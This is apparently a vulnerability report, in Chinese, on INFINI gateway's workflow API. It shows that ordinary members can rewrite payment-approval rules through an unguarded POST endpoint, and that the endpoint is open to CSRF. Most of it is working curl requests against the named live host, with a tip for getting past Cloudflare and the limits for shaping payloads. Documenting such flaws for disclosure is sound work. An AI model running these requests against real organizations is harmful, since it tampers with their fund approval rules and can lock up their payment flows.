# INFINI gateway 组织审批工作流：POST 写面漏权限门 + CSRF

## 一句话

`PUT /organization/workflow/definitions/{id}` 有 `approval_rules.manage` 权限门，
`POST /organization/workflow/definitions`（批量写/建）没有 —— 普通 Member 可改写本组织全部出金审批规则；
且该 POST 接受 `text/plain`、不校验 Origin，浏览器简单请求即可跨站触发。

- 类别：越权 / 权限提升（写面漏鉴权）+ CSRF
- 定级：medium（未直接放大出金额度，实际增量是审批策略篡改与资金流程 DoS）

## 前置条件

- 目标组织内**任意一个已登录成员**的会话：`Cookie: access_token=<JWT>`。
  - 最强的前提其实很弱：用自己的组织 Admin 发邀请 → 自助注册 → 就是一个 `is_owner=false` 的普通 Member。
  - 邀请/注册链路（用于自建测试账号）：
    - `POST /portal/organization/invitations`，`role_ids=[<member_role_uuid>]`
    - `POST .../complete-invitation-registration`
- 该成员**只需** `fund_flow.submit=true`，**不需要** `approval_rules.manage`（这正是漏洞点）。
- 能过前端 Cloudflare（实测经出口代理 `http://127.0.0.1:17890`，并带上完整 Chrome 头；注意别让全局 `HTTP_PROXY` 干扰）。

## 第 0 步：确认权限面（别跳过，这是判据的基线）

```bash
curl -sS 'https://gateway.infini.money/portal/organization/members/me/permissions' \
  -H 'Cookie: access_token=<MEMBER_AT>'
```

期望：

```json
{"code":0,"data":{...,"approval_rules":{"manage":{"available":false}},
                       ...,"fund_flow":{"submit":{"available":true}}, ...}}
```

同时拿工作流现状做回读基线：

```bash
curl -sS 'https://gateway.infini.money/organization/workflow/definitions?business_type=Withdraw' \
  -H 'Cookie: access_token=<MEMBER_AT>'
```

记下 `workflow id`、`version`、`config.payment_approval.rules.exemption`。

## 第 1 步：负向对照 —— PUT 确实有门

```bash
curl -sS -i -X PUT 'https://gateway.infini.money/organization/workflow/definitions/<ID>' \
  -H 'Cookie: access_token=<MEMBER_AT>' \
  -H 'Content-Type: application/json' \
  --data '{"config":{"schema_version":2,"mode":"standard",
            "maker_review":{"enabled":false,"approvers":[]},
            "payment_approval":{"approvers":[],"rules":{"exemption":{"per_payment_limit_usd":"100","daily_limit_usd":"100"}}}},
           "expected_version":<V>}'
```

期望（Member）：

```
HTTP/1.1 403
{"code":105001,"message":"Missing approval_rules.manage permission","data":null}
```

回读 `version` 未变。→ 证明「权限门存在，但只覆盖了 PUT」。

## 第 2 步：绕过 —— POST 写面无同一校验

```bash
curl -sS -i -X POST 'https://gateway.infini.money/organization/workflow/definitions' \
  -H 'Cookie: access_token=<MEMBER_AT>' \
  -H 'Content-Type: application/json' \
  --data '{"config":{"schema_version":2,"mode":"standard",
            "maker_review":{"enabled":false,"approvers":[]},
            "payment_approval":{"approvers":[],"rules":{"exemption":{"per_payment_limit_usd":"7","daily_limit_usd":"7"}}}}}'
```

期望（实测）：

```
HTTP/1.1 200
{"code":0,"message":"","data":{"workflow_ids":[3127,3128,3129,3130,3131]}}
```

要点：**body 里不要带 `id`、也不要带 `expected_version`** —— POST 不需要，带上反而可能触发校验分支。

## 第 3 步：回读确认真的落库、且对全部 business_type 生效

```bash
curl -sS 'https://gateway.infini.money/organization/workflow/definitions?business_type=Withdraw' \
  -H 'Cookie: access_token=<MEMBER_AT>'
# 以及不带 business_type 的全量视图（关键：验证"未过滤的其它定义也被改"）
curl -sS 'https://gateway.infini.money/organization/workflow/definitions' \
  -H 'Cookie: access_token=<MEMBER_AT>'
```

实测现象：5 条定义（3127/3128/3129/3130/3131）的
`config.payment_approval.rules.exemption = {"per_payment_limit_usd":"7","daily_limit_usd":"7"}`，
被改的那条 `version` 由 2 → 3；其中 3130/3131 是此前不存在的定义，被一次性新建。

## 第 4 步：CSRF —— 简单请求在浏览器侧可直接跨站

同一 JSON 体，只改两个头：

```bash
curl -sS -i -X POST 'https://gateway.infini.money/organization/workflow/definitions' \
  -H 'Cookie: access_token=<ANY_MEMBER_AT>' \
  -H 'Origin: https://evil.example' \
  -H 'Content-Type: text/plain' \
  --data '{"config":{"schema_version":2,"mode":"standard",
            "maker_review":{"enabled":false,"approvers":[]},
            "payment_approval":{"approvers":[],"rules":{"exemption":{"per_payment_limit_usd":"9","daily_limit_usd":"9"}}}}}'
```

实测：`200 {"code":0,...}`，回读 `exemption=9/9`、`version=8`。
`application/x-www-form-urlencoded` 同样 200（10/10, v9）。

对照组（区分"仅服务端不校验 Origin" vs "真 CORS 可读"）：

```bash
curl -sS -i -X OPTIONS 'https://gateway.infini.money/organization/workflow/definitions' \
  -H 'Origin: https://evil.example' \
  -H 'Access-Control-Request-Method: POST' \
  -H 'Access-Control-Request-Headers: content-type'
```

实测**无任何 `Access-Control-Allow-*` 头** ⇒ 响应读不到（盲 CSRF），但写是照成的；PUT 形态因非简单请求且无 CORS 放行，浏览器侧不可利用，只有服务端不校验 Origin 的价值。

## 服务端参数边界（写 payload 时必须守，否则 51/30013）

| 字段 | 允许范围 | 越界回显 |
|---|---|---|
| `payment_approval.rules.exemption.per_payment_limit_usd` | 1–100（字符串） | `30013 "per payment limit must be between 1 and 100"` |
| `...daily_limit_usd` | 1–500 | `30013 "daily limit must be between 1 and 500"` |
| `mode` | `standard` / `advanced` | 校验失败 |
| 顶层未知键（如 `zzz9k`） | 拒绝 | `51 Validation Failed`，且不落库 |

`approvers` 会被服务端归一为 org admin，所以**不能**通过塞自己的 user_id 变成审批人。

## 影响边界（定级依据，别过度声称）

- 新组织默认 `exemption` 已是 100 USD / 日 500 USD，普通 Member 本来就能让 ≤100 USD 的单据走到 `ready_to_pay`，因此本漏洞**不是**"绕过审批直接出金"。
- 真正的增量：
  1. **下调豁免**（如 7/7 甚至 1/1）→ 全员所有付款都被强制多级审批，且组织内无 `approval_rules.manage` 的人无法改回 = 资金流程 DoS；
  2. 打开 `maker_review.enabled` / 改 `approvers` → 制造无效审批链；
  3. 切 `mode`（standard/advanced）改变审批语义；
  4. 凭空 `POST` 新建本不存在的定义。
- `execute` 一步在实测中被 Cloudflare 403 挡住（环境阻断，**不是**证否），因此未能进一步区分是权限拒绝还是业务码 30005。

## 判据速记

成立 = ① Member 的 `approval_rules.manage=false`；② 同一会话 PUT 同一资源 403 `105001`；③ POST 200 且回读 config/version 变化。
只要②不成立（PUT 也放行），说明该账号有权限，这条不成立。

## 通用迁移

这套「PUT 有门、POST 无门」的写面漏鉴权在批量写 API（definitions / templates / rules / policies）里很常见，测试时：
对每个资源族的**所有方法**（GET/PUT/POST/PATCH/DELETE、含 /batch /bulk /import 变体）用同一个无权限会话各打一遍，别只验证文档里那个方法。
